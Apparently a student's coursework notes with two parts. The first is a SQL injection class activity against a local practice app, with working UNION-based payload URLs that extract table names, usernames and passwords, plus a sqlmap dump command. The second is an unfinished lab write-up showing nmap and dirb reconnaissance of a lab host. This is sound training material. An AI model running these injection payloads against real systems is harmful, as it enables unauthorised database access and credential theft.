# Class Activity 9.1 SQLi Review

**Deliverables**
1. ![{77CA36A4-4E45-4E96-A795-98EE8B1CDB77}](https://github.com/user-attachments/assets/ef9a50f8-10af-45d3-bc50-ec0a8f783bb7)
2. ![{64A1A41C-2B2D-4E28-9818-8EE2F07EB85F}](https://github.com/user-attachments/assets/b3e9d9b4-fa44-4097-bd35-5bb16bcb4ace)
3. ![{28963E04-41D3-47AD-9A2F-00B2A74BC886}](https://github.com/user-attachments/assets/affa556c-d31d-423c-9c08-0b972980e97d)
4. ```http://127.0.0.1:8090/Less-1?id=-1%27%20union%20all%20select%201,DATABASE(),CURRENT_USER;%20--+```
![{51078B65-EC8D-40F3-8214-407ED971206D}](https://github.com/user-attachments/assets/8163dc14-b34e-4fb3-bd76-df85721c2581)
5. ```http://127.0.0.1:8090/Less-1?id=-1%27%20union%20all%20select%201,2,GROUP_CONCAT(table_name)%20FROM%20information_schema.tables%20--+```
![{4BD34B9F-7025-4154-8E51-57F6C2D2140A}](https://github.com/user-attachments/assets/3a24b92e-ddcf-4d18-9e07-10ce9662124d)
6. ```http://127.0.0.1:8090/Less-1?id=-1%27%20union%20all%20select%201,2,GROUP_CONCAT(username)%20FROM%20users%20--+```
![{BA0E4791-1758-48DC-AF79-87A26473C432}](https://github.com/user-attachments/assets/0d19be8e-eded-404e-a9ff-5161fe690f1b)
```http://127.0.0.1:8090/Less-1?id=-1%27%20union%20all%20select%201,2,GROUP_CONCAT(password)%20FROM%20users%20--+```
![{44B33B3A-F1E2-4B88-8DDD-F66D9B406459}](https://github.com/user-attachments/assets/a5294296-f36d-478d-81df-37966ad2c25e)

**Deliverable 7**
```
# -D specifies database, --dump outputs to terminal, -T specifies the table.
sqlmap http://127.0.0.1:8090/Less-1?id=1 -D security --dump -T users
```
![{B91A1E83-AE13-4AB4-8C27-7C62BAA77A27}](https://github.com/user-attachments/assets/16239ce6-7075-4bbd-b14d-747b96ed352e)

**Notes**
```
# union allows you to add on to a table another query right, left, or all.
union

# Group concat allows you to combine the array of results in a string.
GROUP_CONCAT(table_name)

# +--
The + in the url is a space and the -- is sql synatx to ignore everything after the --.
```

# Lab 9.2 - Exploit Gloin
 - Target IP Address - 10.0.5.31
```sudo namp -sn 10.0.5.0/24 --dns-servers 10.0.5.22```
 - Open Ports - 22 ssh version 7.7, 443 tcp http apache httpd 2.4.51 openssl 1.1.1 php 7.3.31, ms-wbt-server Microsoft Terminal Services.
```nmap -sV 10.0.5.31```
 - web page directories ```dirb https://10.0.5.31```
```
---- Scanning URL: https://10.0.5.31/ ----
+ https://10.0.5.31/aux (CODE:403|SIZE:300)                                                                                                                                                                                                
+ https://10.0.5.31/cgi-bin/ (CODE:403|SIZE:300)                                                                                                                                                                                           
+ https://10.0.5.31/com1 (CODE:403|SIZE:300)                                                                                                                                                                                               
+ https://10.0.5.31/com2 (CODE:403|SIZE:300)                                                                                                                                                                                               
+ https://10.0.5.31/com3 (CODE:403|SIZE:300)                                                                                                                                                                                               
+ https://10.0.5.31/con (CODE:403|SIZE:300)                                                                                                                                                                                                
==> DIRECTORY: https://10.0.5.31/dashboard/                                                                                                                                                                                                
+ https://10.0.5.31/examples (CODE:503|SIZE:400)                                                                                                                                                                                           
+ https://10.0.5.31/favicon.ico (CODE:200|SIZE:30894)                                                                                                                                                                                      
==> DIRECTORY: https://10.0.5.31/img/                                                                                                                                                                                                      
+ https://10.0.5.31/index.php (CODE:302|SIZE:0)                                                                                                                                                                                            
+ https://10.0.5.31/licenses (CODE:403|SIZE:419)                                                                                                                                                                                           
+ https://10.0.5.31/lpt1 (CODE:403|SIZE:300)                                                                                                                                                                                               
+ https://10.0.5.31/lpt2 (CODE:403|SIZE:300)                                                                                                                                                                                               
+ https://10.0.5.31/nul (CODE:403|SIZE:300)                                                                                                                                                                                                
+ https://10.0.5.31/phpmyadmin (CODE:403|SIZE:419)                                                                                                                                                                                         
+ https://10.0.5.31/prn (CODE:403|SIZE:300)                                                                                                                                                                                                
+ https://10.0.5.31/server-info (CODE:403|SIZE:419)                                                                                                                                                                                        
+ https://10.0.5.31/server-status (CODE:403|SIZE:419)                                                                                                                                                                                      
+ https://10.0.5.31/webalizer (CODE:403|SIZE:419) 
```
 - Discovered Vulnerability
 - How you achieved a foothold
 - How you achieved root/Administrative level compromise
 - User Flag
 - Root Flag
 - How might the vulnerabilities be mitigated by the systems administrator and developer?




